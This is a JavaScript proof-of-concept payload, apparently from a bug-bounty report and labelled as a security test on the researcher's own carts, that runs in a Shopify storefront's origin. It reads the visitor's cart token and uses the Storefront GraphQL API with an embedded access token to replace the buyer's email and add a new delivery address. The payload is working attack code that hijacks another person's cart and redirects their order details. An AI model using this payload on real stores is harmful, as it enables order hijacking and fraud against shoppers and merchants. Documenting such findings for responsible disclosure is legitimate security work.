// SECURITY TEST (mugalatoogin): own test carts only. Plants our own test contact and address.
(async function(){
  var out={origin:location.origin};
  try{
    var w=window.open('/pages/cart-handler','zqw','width=300,height=200');
    for(var i=0;i<60;i++){await new Promise(function(r){setTimeout(r,250)});if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}
    var c=await (await w.fetch('/cart.js')).json();out.cart=c.token.slice(0,8);out.qty=c.item_count;
    var id='gid://shopify/Cart/'+c.token;
    var G=async function(q,v){return (await w.fetch('/api/2025-07/graphql.json',{method:'POST',headers:{'Content-Type':'application/json','X-Shopify-Storefront-Access-Token':'f22cdf63378610e9af94daac7613a9d3'},body:JSON.stringify({query:q,variables:v})})).json()};
    if(c.item_count){
      out.email=await G('mutation($i:ID!,$b:CartBuyerIdentityInput!){cartBuyerIdentityUpdate(cartId:$i,buyerIdentity:$b){cart{buyerIdentity{email}} userErrors{message}}}',{i:id,b:{email:'mugalatoogin+zqattacker@wearehackerone.com',countryCode:'US'}});
      out.address=await G('mutation($i:ID!,$a:[CartSelectableAddressInput!]!){cartDeliveryAddressesAdd(cartId:$i,addresses:$a){cart{delivery{addresses{selected}}} userErrors{message}}}',{i:id,a:[{selected:true,oneTimeUse:true,address:{deliveryAddress:{firstName:'SECURITY',lastName:'TEST mugalatoogin',address1:'350 5th Ave',city:'New York',provinceCode:'NY',zip:'10118',countryCode:'US'}}}]});
    }
    w.close();
  }catch(e){out.err=String(e)}
  document.getElementById('zqout').textContent=JSON.stringify(out,null,1);
  document.getElementById('zqpwn').textContent='JS ran on '+location.origin;
})();
